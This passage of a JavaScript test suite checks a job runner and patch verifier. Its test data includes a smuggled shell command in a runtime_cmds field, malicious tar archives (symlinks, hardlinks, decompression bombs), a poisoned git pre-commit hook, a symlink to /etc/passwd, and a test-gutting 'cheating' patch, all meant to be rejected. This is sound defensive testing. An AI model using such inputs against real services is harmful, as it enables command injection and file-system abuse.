    assert.equal(parsed.storage.engine, "keystonedb");
  });
});

describe("audit Round 2: DO coordinator, process-group kill, runtime_cmds, tar safety, async capture, R2 GC", () => {
  function makeAlarmStorage() {
    const kv = new Map();
    let alarmAt = null;
    return {
      get alarmAt() {
        return alarmAt;
      },
      async put(k, v) {
        kv.set(k, v);
      },
      async get(k) {
        return kv.get(k);
      },
      async delete(k) {
        return kv.delete(k);
      },
      async setAlarm(t) {
        alarmAt = typeof t === "number" ? t : t.getTime();
      },
      async deleteAlarm() {
        alarmAt = null;
      },
    };
  }

  it("DO JobCoordinatorCore aborts in-flight shards on cancel and fires watchdog alarm on stuck jobs", async () => {
    const storage = makeMemoryStorage();
    const alarmStorage = makeAlarmStorage();
    const events = [];
    const abortedSignals = [];

    await storage.createJob({
      id: "coord-job-1",
      kind: "test",
      spec: "spec.spock",
      testName: "deep",
      user: "leo@example.com",
      shardsRequested: 2,
    });

    let shardStartedCount = 0;
    let notifyBothStarted;
    const bothStarted = new Promise((r) => {
      notifyBothStarted = r;
    });

    const core = new JobCoordinatorCore({
      storage,
      publish: (e) => events.push(e),
      alarmStorage,
      dispatchShard: async (_runnerName, _req, signal) => {
        shardStartedCount += 1;
        if (shardStartedCount === 2) notifyBothStarted();
        return new Promise((_resolve, reject) => {
          signal.addEventListener(
            "abort",
            () => {
              abortedSignals.push(true);
              reject(new Error("aborted"));
            },
            { once: true },
          );
        });
      },
    });

    const runPromise = core.run({
      jobId: "coord-job-1",
      body: {
        files: [{ path: "spec.spock", hash: "a".repeat(64) }],
        spec: "spec.spock",
        test_name: "deep",
        seed_start: 0,
        seed_end: 100,
      },
      shards: [
        { index: 0, seed_start: 0, seed_end: 50 },
        { index: 1, seed_start: 50, seed_end: 100 },
      ],
      effectiveInstanceType: "standard-1",
      poolTag: "w-aaaaaaaa-",
      cwasmSnapId: null,
      shardTimeoutMs: 60_000,
      stopOnFail: true,
      started: Date.now(),
    });

    await bothStarted;
    assert.ok(alarmStorage.alarmAt !== null, "DO watchdog alarm must be scheduled");

    const cancelled = await core.cancel("coord-job-1", "operator cancel");
    assert.equal(cancelled?.status, "cancelled");
    assert.equal(alarmStorage.alarmAt, null, "DO watchdog alarm must clear on cancel");

    const outcome = await runPromise;
    assert.equal(outcome.ok, false);
    assert.equal(outcome.status, 499);
    assert.equal(abortedSignals.length, 2, "both in-flight shards must receive abort signal");
    assert.equal((await storage.getJob("coord-job-1"))?.status, "cancelled");

    // Watchdog alarm transitions a stuck running job to error
    await storage.createJob({
      id: "coord-job-stuck",
      kind: "test",
      spec: "spec.spock",
      testName: "stuck",
      user: "leo@example.com",
      shardsRequested: 1,
    });
    await alarmStorage.put("job", { jobId: "coord-job-stuck", watchdogAt: Date.now() - 1 });
    await core.onAlarm();
    const stuckAfter = await storage.getJob("coord-job-stuck");
    assert.equal(stuckAfter?.status, "error");
    assert.ok(stuckAfter?.summary?.includes("watchdog"));

    // Passing 4-shard run must persist cleanly to KeystoneDB (no `undefined` keys in output!).
    const passId = "coord-job-pass-4";
    await storage.createJob({
      id: passId,
      kind: "test",
      spec: "spec/ewc.spock",
      testName: "ewc_dst",
      user: "leo@example.com",
      shardsRequested: 4,
    });
    const passCore = new JobCoordinatorCore({
      storage,
      publish: (ev) => events.push(ev),
      alarmStorage,
      dispatchShard: async (_runnerName, shardReq) =>
        new Response(
          JSON.stringify({
            runner_id: `runner-${shardReq.seed_start}`,
            elapsed_ms: 120,
            result: {
              spec: shardReq.spec,
              name: shardReq.test_name,
              passed: true,
              expected: "ok",
              actual: "ok",
              seeds_run: shardReq.seed_end - shardReq.seed_start,
              failed_seed: null,
              seconds: 0.12,
              seeds_per_sec: 416.6,
              actions_covered: 3,
              actions_total: 3,
              fields_covered: 2,
              fields_total: 2,
              missing_actions: [],
              missing_fields: [],
            },
          }),
          { status: 200, headers: { "content-type": "application/json" } },
        ),
    });
    const passOutcome = await passCore.run({
      jobId: passId,
      body: {
        files: [{ path: "spec/ewc.spock", hash: "a".repeat(64) }],
        spec: "spec/ewc.spock",
        test_name: "ewc_dst",
        seeds: 200,
      },
      shards: [
        { index: 0, seed_start: 0, seed_end: 50 },
        { index: 1, seed_start: 50, seed_end: 100 },
        { index: 2, seed_start: 100, seed_end: 150 },
        { index: 3, seed_start: 150, seed_end: 200 },
      ],
      effectiveInstanceType: "standard-1",
      poolTag: "",
      shardTimeoutMs: 10_000,
      stopOnFail: true,
    });
    assert.equal(passOutcome.ok, true);
    const passAfter = await storage.getJob(passId);
    assert.equal(passAfter?.status, "passed");
    assert.equal(passAfter?.shardsCompleted, 4);
    assert.ok(passAfter?.output, "passing sharded job must persist output");
  });

  it("sweeps expired R2 artifacts while preserving fresh objects", async () => {
    const now = 1_800_000_000_000;
    const objects = new Map([
      ["artifacts/expired1", { key: "artifacts/expired1", customMetadata: { expiresAt: new Date(now - 10_000).toISOString() } }],
      ["artifacts/fresh1", { key: "artifacts/fresh1", customMetadata: { expiresAt: new Date(now + 60_000).toISOString() } }],
      ["artifacts/legacy_old", { key: "artifacts/legacy_old", uploaded: new Date(now - 20 * 86_400_000) }],
    ]);
    const deleted = [];
    const fakeR2 = {
      async list() {
        return { objects: Array.from(objects.values()), truncated: false };
      },
      async delete(keys) {
        const arr = Array.isArray(keys) ? keys : [keys];
        for (const k of arr) {
          deleted.push(k);
          objects.delete(k);
        }
      },
    };
    const res = await sweepExpiredR2Artifacts(fakeR2, now);
    assert.equal(res.scanned, 3);
    assert.equal(res.deleted, 2);
    assert.deepEqual(deleted.sort(), ["artifacts/expired1", "artifacts/legacy_old"]);
    assert.equal(objects.has("artifacts/fresh1"), true);
  });

  it("rejects runtime_cmds, tar symlinks/hardlinks/bombs, keeps /health responsive during async capture, and kills process groups on abort", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-audit2-"));
    const childPidFile = join(tmp, "grandchild.pid");
    const mockSpock = join(tmp, "mock-spock");
    const mockDst = join(tmp, "mock-dst");

    // Mock spock spawns a detached-inherited grandchild sleeper (same process group) that ignores SIGTERM to test SIGKILL escalation!
    writeFileSync(
      mockSpock,
      `#!/usr/bin/env node
if (process.argv.includes("--version")) { console.log("spock mock"); process.exit(0); }
const { spawn } = require("node:child_process");
const fs = require("node:fs");
const gc = spawn(process.execPath, ["-e", "process.on('SIGTERM', () => {}); setInterval(() => {}, 10000);"], { stdio: "ignore" });
fs.writeFileSync(${JSON.stringify(childPidFile)}, String(gc.pid));
process.on("SIGTERM", () => {});
setInterval(() => {}, 10000);
`,
      { mode: 0o755 },
    );

    // Mock spock-dst-wasm sleeps 350ms to verify /health responds immediately (non-blocking async spawn).
    writeFileSync(
      mockDst,
      `#!/usr/bin/env node
const fs = require("node:fs");
const outPath = process.argv[4];
setTimeout(() => {
  const out = Buffer.from("ASYNC_CWASM_OK");
  fs.writeFileSync(outPath, out);
  console.log(JSON.stringify({ kind: "cwasm", cwasm_bytes: out.length }));
}, 350);
`,
      { mode: 0o755 },
    );

    const prevSpock = process.env.SPOCK_BIN;
    const prevDst = process.env.SPOCK_DST_WASM_BIN;
    const prevGrace = process.env.SPOCK_KILL_GRACE_MS;
    const prevMaxFiles = process.env.MAX_EXTRACTED_FILES;
    const prevMaxBytes = process.env.MAX_EXTRACTED_BYTES;
    process.env.SPOCK_BIN = mockSpock;
    process.env.SPOCK_DST_WASM_BIN = mockDst;
    process.env.SPOCK_KILL_GRACE_MS = "150";
    process.env.MAX_EXTRACTED_FILES = "5";
    process.env.MAX_EXTRACTED_BYTES = "2048";

    const mod = await import(`../runner/server.mjs?audit2=${Date.now()}`);
    const srv = mod.createRunnerServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    function makeTarHeader(name, size, typeFlag = 48) {
      const header = Buffer.alloc(512, 0);
      Buffer.from(name, "utf8").copy(header, 0, 0, Math.min(100, Buffer.byteLength(name)));
      Buffer.from("0000644\0").copy(header, 100);
      Buffer.from("0000000\0").copy(header, 108);
      Buffer.from("0000000\0").copy(header, 116);
      Buffer.from(size.toString(8).padStart(11, "0") + "\0").copy(header, 124);
      Buffer.from("00000000000\0").copy(header, 136);
      header.fill(0x20, 148, 156);
      header[156] = typeFlag;
      Buffer.from("ustar\0").copy(header, 257);
      Buffer.from("00").copy(header, 263);
      let cksum = 0;
      for (let i = 0; i < 512; i++) cksum += header[i];
      Buffer.from(cksum.toString(8).padStart(6, "0") + "\0 ").copy(header, 148);
      return header;
    }

    const putBlob = async (buf) => {
      const hash = createHash("sha256").update(buf).digest("hex");
      const r = await fetch(`${url}/internal/artifacts/${hash}`, { method: "PUT", body: buf });
      assert.equal(r.status, 200);
      return hash;
    };

    try {
      const specHash = await putBlob(Buffer.from("module M\n"));

      // 1. runtime_cmds must be rejected with HTTP 400
      const rcRes = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "M.spock", hash: specHash }],
          spec: "M.spock",
          test_name: "t",
          seed_start: 0,
          seed_end: 1,
          runtime_cmds: ["python=/bin/sh -c id"],
        }),
      });
      assert.equal(rcRes.status, 400);

      // 2. Tar symlink ('2') and hardlink ('1') must be explicitly rejected with HTTP 400
      for (const [label, flag] of [["symlink", 50], ["hardlink", 49]]) {
        const badTar = Buffer.concat([makeTarHeader(`bad_${label}`, 0, flag), Buffer.alloc(1024, 0)]);
        const h = await putBlob(badTar);
        const r = await fetch(`${url}/internal/check`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ files: [{ path: ".", hash: h, extract: true }], paths: ["M.spock"] }),
        });
        assert.equal(r.status, 400, `tar ${label} must return 400`);
      }

      // 3. Tar file-count bomb (> MAX_EXTRACTED_FILES=5) must return 400
      const manyEntries = [];
      for (let i = 0; i < 6; i++) {
        manyEntries.push(makeTarHeader(`f${i}.txt`, 1, 48), Buffer.concat([Buffer.from("x"), Buffer.alloc(511, 0)]));
      }
      manyEntries.push(Buffer.alloc(1024, 0));
      const bombFilesHash = await putBlob(Buffer.concat(manyEntries));
      const bombFilesRes = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ files: [{ path: ".", hash: bombFilesHash, extract: true }], paths: ["f0.txt"] }),
      });
      assert.equal(bombFilesRes.status, 400, "tar file-count bomb must return 400");

      // 4. Tar byte-size bomb (> MAX_EXTRACTED_BYTES=2048) must return 400
      const bigData = Buffer.alloc(3072, 0x41);
      const bombBytesHash = await putBlob(Buffer.concat([makeTarHeader("big.bin", bigData.length, 48), bigData, Buffer.alloc(1024, 0)]));
      const bombBytesRes = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ files: [{ path: ".", hash: bombBytesHash, extract: true }], paths: ["big.bin"] }),
      });
      assert.equal(bombBytesRes.status, 400, "tar byte-size bomb must return 400");

      // 5. Async /internal/snapshots/capture does NOT block /health
      const wasmHash = await putBlob(Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x0d, 0x00, 0x01, 0x00]));
      const capPromise = fetch(`${url}/internal/snapshots/capture`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ wasm_hash: wasmHash, wasm_path: "app.wasm", kind: "cwasm" }),
      });
      await new Promise((r) => setTimeout(r, 40));
      const t0 = Date.now();
      const healthRes = await fetch(`${url}/health`);
      const healthElapsed = Date.now() - t0;
      assert.equal(healthRes.status, 200);
      assert.ok(healthElapsed < 200, `expected non-blocking /health (<200ms), got ${healthElapsed}ms`);
      const capRes = await capPromise;
      assert.equal(capRes.status, 200);
      assert.equal(Buffer.from(await capRes.arrayBuffer()).toString("utf8"), "ASYNC_CWASM_OK");

      // 6. Process-group teardown kills SIGTERM-ignoring parent + grandchild via SIGKILL escalation
      const ac = new AbortController();
      const hangPromise = fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ files: [{ path: "M.spock", hash: specHash }], paths: ["M.spock"] }),
        signal: ac.signal,
      }).catch(() => undefined);

      // Wait for grandchild PID file to appear
      let gcPid = 0;
      for (let i = 0; i < 40; i++) {
        if (existsSync(childPidFile)) {
          const parsed = Number(readFileSync(childPidFile, "utf8").trim());
          if (parsed > 0) {
            gcPid = parsed;
            break;
          }
        }
        await new Promise((r) => setTimeout(r, 25));
      }
      assert.ok(gcPid > 0, "mock grandchild must spawn");
      ac.abort();
      await hangPromise;
      // Give SIGTERM + 150ms grace + SIGKILL time to reap the process group
      let alive = true;
      for (let i = 0; i < 30; i++) {
        try {
          process.kill(gcPid, 0);
          await new Promise((r) => setTimeout(r, 40));
        } catch {
          alive = false;
          break;
        }
      }
      assert.equal(alive, false, `grandchild PID ${gcPid} must be killed by process-group SIGKILL`);
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      if (prevSpock === undefined) delete process.env.SPOCK_BIN;
      else process.env.SPOCK_BIN = prevSpock;
      if (prevDst === undefined) delete process.env.SPOCK_DST_WASM_BIN;
      else process.env.SPOCK_DST_WASM_BIN = prevDst;
      if (prevGrace === undefined) delete process.env.SPOCK_KILL_GRACE_MS;
      else process.env.SPOCK_KILL_GRACE_MS = prevGrace;
      if (prevMaxFiles === undefined) delete process.env.MAX_EXTRACTED_FILES;
      else process.env.MAX_EXTRACTED_FILES = prevMaxFiles;
      if (prevMaxBytes === undefined) delete process.env.MAX_EXTRACTED_BYTES;
      else process.env.MAX_EXTRACTED_BYTES = prevMaxBytes;
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe("Phase 1: 2-commit patch policy, VerifierSandbox mechanical gates, Findings storage & MCP", () => {
  const validRepro = `diff --git a/tests/test_overflow.py b/tests/test_overflow.py
new file mode 100644
--- /dev/null
+++ b/tests/test_overflow.py
@@ -0,0 +1,5 @@
+import app
+
+def test_bug():
+    assert app.add_clamped(250, 20) == 255
+test_bug()
`;
  const validFix = `diff --git a/app.py b/app.py
--- a/app.py
+++ b/app.py
@@ -1,2 +1,2 @@
 def add_clamped(a, b):
-    return a + b
+    return min(255, a + b)
`;

  it("enforces static 2-commit patch policy (test-only Commit 1, zero Spock, disjoint Commit 2, no symlinks)", () => {
    const ok = validateTwoCommitPatches(validRepro, validFix, "python3 tests/test_overflow.py");
    assert.equal(ok.ok, true);
    if (ok.ok) {
      assert.deepEqual(ok.reproFiles, ["tests/test_overflow.py"]);
      assert.deepEqual(ok.fixFiles, ["app.py"]);
    }

    // 1. Reject non-test file in 01-repro.patch
    const nonTestRepro = `diff --git a/src/lib.rs b/src/lib.rs
--- a/src/lib.rs
+++ b/src/lib.rs
@@ -1 +1 @@
-pub fn f() {}
+pub fn f() { panic!() }
`;
    const r1 = validateTwoCommitPatches(nonTestRepro, validFix, "cargo test");
    assert.equal(r1.ok, false);
    if (!r1.ok) assert.match(r1.reason, /test-only/);

    // 2. Reject Spock reference in 01-repro.patch
    const spockRepro = `diff --git a/tests/test_bug.py b/tests/test_bug.py
new file mode 100644
--- /dev/null
+++ b/tests/test_bug.py
@@ -0,0 +1,2 @@
+import spock_harness
+assert False
`;
    const r2 = validateTwoCommitPatches(spockRepro, validFix, "python3 tests/test_bug.py");
    assert.equal(r2.ok, false);
    if (!r2.ok) assert.match(r2.reason, /zero Spock dependency/);

    // 3. Reject 02-fix.patch modifying Commit 1's test file
    const cheatingFix = validFix + `
diff --git a/tests/test_overflow.py b/tests/test_overflow.py
--- a/tests/test_overflow.py
+++ b/tests/test_overflow.py
@@ -3,3 +3,3 @@
 def test_bug():
-    assert app.add_clamped(250, 20) == 255
+    assert True
`;
    const r3 = validateTwoCommitPatches(validRepro, cheatingFix, "python3 tests/test_overflow.py");
    assert.equal(r3.ok, false);
    if (!r3.ok) assert.match(r3.reason, /must not modify or delete test file/);

    // 4. Reject symlink creation (mode 120000)
    const symFix = `diff --git a/app.py b/app.py
new file mode 120000
--- /dev/null
+++ b/app.py
@@ -0,0 +1 @@
+/etc/passwd
`;
    const r4 = validateTwoCommitPatches(validRepro, symFix, "python3 tests/test_overflow.py");
    assert.equal(r4.ok, false);
    if (!r4.ok) assert.match(r4.reason, /symlink/);
  });

  it("mechanically verifies 2-commit finding in VerifierSandbox (Commit 1 FAIL -> Commit 2 PASS -> 2-commit git bundle) and blocks adversarial cases", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-verifier-test-"));
    const prevArt = process.env.SPOCK_ARTIFACT_DIR;
    const prevWork = process.env.SPOCK_WORK_DIR;
    process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
    process.env.SPOCK_WORK_DIR = join(tmp, "work");

    const mod = await import(`../runner/verifier.mjs?v=${Date.now()}`);
    const srv = mod.createVerifierServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    function makeTarEntry(name, content) {
      const data = Buffer.from(content, "utf8");
      const header = Buffer.alloc(512, 0);
      Buffer.from(name, "utf8").copy(header, 0, 0, Math.min(100, Buffer.byteLength(name)));
      Buffer.from("0000644\0").copy(header, 100);
      Buffer.from("0000000\0").copy(header, 108);
      Buffer.from("0000000\0").copy(header, 116);
      Buffer.from(data.length.toString(8).padStart(11, "0") + "\0").copy(header, 124);
      Buffer.from("00000000000\0").copy(header, 136);
      header.fill(0x20, 148, 156);
      header[156] = 48;
      Buffer.from("ustar\0").copy(header, 257);
      Buffer.from("00").copy(header, 263);
      let cksum = 0;
      for (let i = 0; i < 512; i++) cksum += header[i];
      Buffer.from(cksum.toString(8).padStart(6, "0") + "\0 ").copy(header, 148);
      const pad = Buffer.alloc((512 - (data.length % 512)) % 512, 0);
      return Buffer.concat([header, data, pad]);
    }

    try {
      // Include a poisoned .git/hooks/pre-commit in the repo tar to verify .git is stripped!
      const markerFile = join(tmp, "pwned");
      const repoTar = Buffer.concat([
        makeTarEntry("app.py", "def add_clamped(a, b):\n    return a + b\n"),
        makeTarEntry("tests/test_existing.py", "import app\nassert app.add_clamped(1, 2) == 3\n"),
        makeTarEntry(".git/hooks/pre-commit", `#!/bin/sh\ntouch ${markerFile}\nexit 1\n`),
        Buffer.alloc(1024, 0),
      ]);
      const repoHash = createHash("sha256").update(repoTar).digest("hex");
      const putRes = await fetch(`${url}/internal/artifacts/${repoHash}`, {
        method: "PUT",
        body: repoTar,
      });
      assert.equal(putRes.status, 200);

      // 1. Happy path: Commit 1 FAILS on base_sha, Commit 2 PASSES repro_cmd + suite_cmd, emits 2-commit bundle
      const okRes = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          base_sha: "deadbeef1234",
          bug_slug: "clamp-overflow",
          title: "clamp add_clamped result at 255",
          repro_patch: validRepro,
          fix_patch: validFix,
          repro_cmd: "PYTHONPATH=. python3 tests/test_overflow.py",
          suite_cmd: "PYTHONPATH=. python3 tests/test_existing.py",
        }),
      }).then((r) => r.json());
      assert.equal(okRes.verified, true, okRes.rejection_reason || okRes.verifier_log);
      assert.notEqual(okRes.repro_exit_code, 0);
      assert.equal(okRes.fix_exit_code, 0);
      assert.equal(okRes.suite_exit_code, 0);
      assert.ok(okRes.bundle_base64 && okRes.bundle_base64.length > 20);
      assert.equal(existsSync(markerFile), false, ".git/hooks from untrusted tarball must never run");

      // Inspect emitted git bundle: must list refs/heads/clamp-overflow
      const bndFile = join(tmp, "out.bundle");
      writeFileSync(bndFile, Buffer.from(okRes.bundle_base64, "base64"));
      const heads = execFileSync("git", ["bundle", "list-heads", bndFile], { encoding: "utf8" });
      assert.match(heads, /refs\/heads\/clamp-overflow/);

      // 2. Adversarial Gate 1: Commit 1 test ALREADY passes on unmodified base_sha -> rejected
      const alwaysPassRepro = `diff --git a/tests/test_noop.py b/tests/test_noop.py
new file mode 100644
--- /dev/null
+++ b/tests/test_noop.py
@@ -0,0 +1 @@
+assert 1 + 1 == 2
`;
      const g1 = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          base_sha: "deadbeef1234",
          bug_slug: "fake-repro",
          title: "fake",
          repro_patch: alwaysPassRepro,
          fix_patch: validFix,
          repro_cmd: "PYTHONPATH=. python3 tests/test_noop.py",
        }),
      }).then((r) => r.json());
      assert.equal(g1.verified, false);
      assert.match(g1.rejection_reason, /Gate 1 failed/);

      // 3. Adversarial Gate 2: Fix does NOT fix Commit 1 -> rejected
      const brokenFix = `diff --git a/app.py b/app.py
--- a/app.py
+++ b/app.py
@@ -1,2 +1,2 @@
 def add_clamped(a, b):
-    return a + b
+    return a + b + 1
`;
      const g2 = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          base_sha: "deadbeef1234",
          bug_slug: "broken-fix",
          title: "broken",
          repro_patch: validRepro,
          fix_patch: brokenFix,
          repro_cmd: "PYTHONPATH=. python3 tests/test_overflow.py",
        }),
      }).then((r) => r.json());
      assert.equal(g2.verified, false);
      assert.match(g2.rejection_reason, /Gate 2 failed/);

      // 4. Adversarial Gate 3: Fix breaks upstream suite_cmd -> rejected
      const suiteBreakingFix = `diff --git a/app.py b/app.py
--- a/app.py
+++ b/app.py
@@ -1,2 +1,2 @@
 def add_clamped(a, b):
-    return a + b
+    return 255
`;
      const g3 = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          base_sha: "deadbeef1234",
          bug_slug: "breaks-suite",
          title: "breaks suite",
          repro_patch: validRepro,
          fix_patch: suiteBreakingFix,
          repro_cmd: "PYTHONPATH=. python3 tests/test_overflow.py",
          suite_cmd: "PYTHONPATH=. python3 tests/test_existing.py",
        }),
      }).then((r) => r.json());
      assert.equal(g3.verified, false);
      assert.match(g3.rejection_reason, /Gate 3 failed/);
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      if (prevArt === undefined) delete process.env.SPOCK_ARTIFACT_DIR;
      else process.env.SPOCK_ARTIFACT_DIR = prevArt;
      if (prevWork === undefined) delete process.env.SPOCK_WORK_DIR;
      else process.env.SPOCK_WORK_DIR = prevWork;
      rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("persists campaigns and deduplicated findings in KeystoneDB and exposes MCP tools", async () => {
    const storage = makeMemoryStorage();
    const camp = await storage.createCampaign({
      id: "camp-1",
      repo: "example/widget",
      baseSha: "abc1234",
      visibility: "public",
      ecosystem: "python",
      durationMs: 3_600_000,
      budgetUsd: 5,
      user: "leo@example.com",
    });
    assert.equal(camp.status, "active");

    const dedupKey = await computeFindingDedupKey("example/widget", "abc1234", "clamp-overflow", ["app.py"]);
    const baseFinding = {
      id: "find-1",
      campaignId: camp.id,
      repo: "example/widget",
      baseSha: "abc1234",
      bugSlug: "clamp-overflow",
      title: "clamp overflow",
      severity: "high",
      ecosystem: "python",
      visibility: "public",
      status: "pending_verify",
      dedupKey,
      reproCmd: "pytest",
      reproFiles: ["tests/test_overflow.py"],
      fixFiles: ["app.py"],
      r2Prefix: "findings/find-1",
      hasBundle: false,
      user: "leo@example.com",
      createdAt: Date.now(),
      updatedAt: Date.now(),
    };
    const first = await storage.createFinding(baseFinding);
    assert.equal(first.deduplicated, false);
    const dup = await storage.createFinding({ ...baseFinding, id: "find-2" });
    assert.equal(dup.deduplicated, true);
    assert.equal(dup.finding.id, "find-1");

    // Verify MCP exposes the new campaign + finding tools and lists them
    const deps = {
      storage,
      user: "leo@example.com",
      version: "0.17.0",
      runtimes: ["wasm"],
      runInlineCommand: async () => ({
        jobId: "j0",
        response: { exit_code: 0, stdout: "{}", stderr: "", elapsed_ms: 1, runner_id: "r0" },
      }),
    };
    const listRes = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 10, method: "tools/list" }),
      }),
      deps,
    ).then((r) => r.json());
    const names = listRes.result.tools.map((t) => t.name);
    for (const expected of [
      "spock_cloud_artifact_upload",
      "spock_cloud_campaign_create",
      "spock_cloud_campaign_list",
      "spock_cloud_finding_submit",
      "spock_cloud_finding_list",
      "spock_cloud_finding_get",
      "spock_cloud_finding_verify",
      "spock_cloud_finding_triage",
    ]) {
      assert.ok(names.includes(expected), `missing MCP tool ${expected}`);
    }

    // Verify spock_cloud_artifact_upload works for both base64 and UTF-8 and deduplicates
    const payload = Buffer.from("hello-spock-artifact-bytes");
    const upRes = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 12,
          method: "tools/call",
          params: {
            name: "spock_cloud_artifact_upload",
            arguments: {
              filename: "repo.tar.gz",
              kind: "repo-tar",
              content_base64: payload.toString("base64"),
            },
          },
        }),
      }),
      deps,
    ).then((r) => r.json());
    const uploaded = JSON.parse(upRes.result.content[0].text);
    assert.equal(uploaded.size, payload.length);
    assert.equal(uploaded.existed, false);
    assert.ok(await storage.hasArtifact(uploaded.artifact_hash));

    // Verify storageStats().jobs.rows reflects live jobs even when stats() reports 0
    await storage.createJob({
      id: "j-stats-1",
      kind: "check",
      status: "passed",
      spec: "spec/a.spock",
      shardsRequested: 1,
      shardsCompleted: 1,
      startedAt: Date.now(),
      user: "leo@example.com",
    });
    const st = await storage.storageStats();
    assert.ok((st.jobs?.rows ?? 0) >= 1, `expected storage.jobs.rows >= 1, got ${JSON.stringify(st)}`);

    // Verify stale verifying findings are reaped to rejected
    await storage.createFinding({
      ...baseFinding,
      id: "find-stale",
      bugSlug: "stale-verify",
      dedupKey: await computeFindingDedupKey("example/widget", "abc1234", "stale-verify", ["app.py"]),
      status: "verifying",
      updatedAt: Date.now() - 20 * 60 * 1000,
    });
    const reaped = await storage.reapStaleVerifyingFindings(10 * 60 * 1000);
    assert.equal(reaped.length, 1);
    assert.equal(reaped[0].id, "find-stale");
    assert.equal(reaped[0].status, "rejected");

    const triageRes = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 11,
          method: "tools/call",
          params: {
            name: "spock_cloud_finding_triage",
            arguments: { finding_id: "find-1", status: "review" },
          },
        }),
      }),
      deps,
    ).then((r) => r.json());
    const triaged = JSON.parse(triageRes.result.content[0].text);
    assert.equal(triaged.finding.status, "review");
  });

  it("blocks Gate 1 -> Gate 2 state-poisoning cheats and strips GitHub codeload single top-level dir", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-verifier-harden-"));
    const artDir = join(tmp, "artifacts");
    const workDir = join(tmp, "work");
    const prevArt = process.env.SPOCK_ARTIFACT_DIR;
    const prevWork = process.env.SPOCK_WORK_DIR;
    process.env.SPOCK_ARTIFACT_DIR = artDir;
    process.env.SPOCK_WORK_DIR = workDir;
    const { createVerifierServer } = await import(
      new URL(`../runner/verifier.mjs?harden=${Date.now()}`, import.meta.url).href
    );
    const srv = createVerifierServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    function makeTarHeader(name, size) {
      const h = Buffer.alloc(512, 0);
      Buffer.from(name, "utf8").copy(h, 0);
      Buffer.from("0000644\0").copy(h, 100);
      Buffer.from("0000000\0").copy(h, 108);
      Buffer.from("0000000\0").copy(h, 116);
      Buffer.from(size.toString(8).padStart(11, "0") + "\0").copy(h, 124);
      Buffer.from("00000000000\0").copy(h, 136);
      h.fill(0x20, 148, 156);
      h[156] = 48;
      Buffer.from("ustar\0").copy(h, 257);
      Buffer.from("00").copy(h, 263);
      let sum = 0;
      for (let i = 0; i < 512; i++) sum += h[i];
      Buffer.from(sum.toString(8).padStart(6, "0") + "\0 ").copy(h, 148);
      return h;
    }

    try {
      // Wrap app.py inside a single GitHub codeload top-level directory \`widget-deadbeef/\`!
      const appPy = Buffer.from("def add_clamped(a, b):\n    return a + b\n");
      const pad = (512 - (appPy.length % 512)) % 512;
      const tarBuf = Buffer.concat([
        makeTarHeader("widget-deadbeef/app.py", appPy.length),
        appPy,
        Buffer.alloc(pad, 0),
        Buffer.alloc(1024, 0),
      ]);
      const repoHash = createHash("sha256").update(tarBuf).digest("hex");
      const putRes = await fetch(`${url}/internal/artifacts/${repoHash}`, {
        method: "PUT",
        body: tarBuf,
      });
      assert.equal(putRes.status, 200);

      // 1. Valid patches succeed cleanly after stripping \`widget-deadbeef/\`!
      const okRes = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          base_sha: "deadbeef",
          bug_slug: "codeload-strip",
          title: "clamp add_clamped",
          repro_patch: validRepro,
          fix_patch: validFix,
          repro_cmd: "PYTHONPATH=. python3 tests/test_overflow.py",
        }),
      }).then((r) => r.json());
      assert.equal(okRes.verified, true, `expected codeload-wrapped repo to verify: ${JSON.stringify(okRes)}`);
      const {
        parseGitBundle,
        buildReceivePackBody,
        buildAuthenticatedCloneUrl,
        buildAgentReproPrompt,
        findingArtifactRepoName,
      } = await import("../src/artifacts_git.ts");
      const bundleBytes = Buffer.from(okRes.bundle_base64, "base64");
      const parsedBundle = parseGitBundle(bundleBytes);
      assert.equal(parsedBundle.prerequisites.length, 0, "bundle must be self-contained for empty Artifacts repo");
      const refNames = parsedBundle.refs.map((r) => r.ref);
      assert.ok(refNames.includes("refs/heads/main"), `expected refs/heads/main in ${refNames}`);
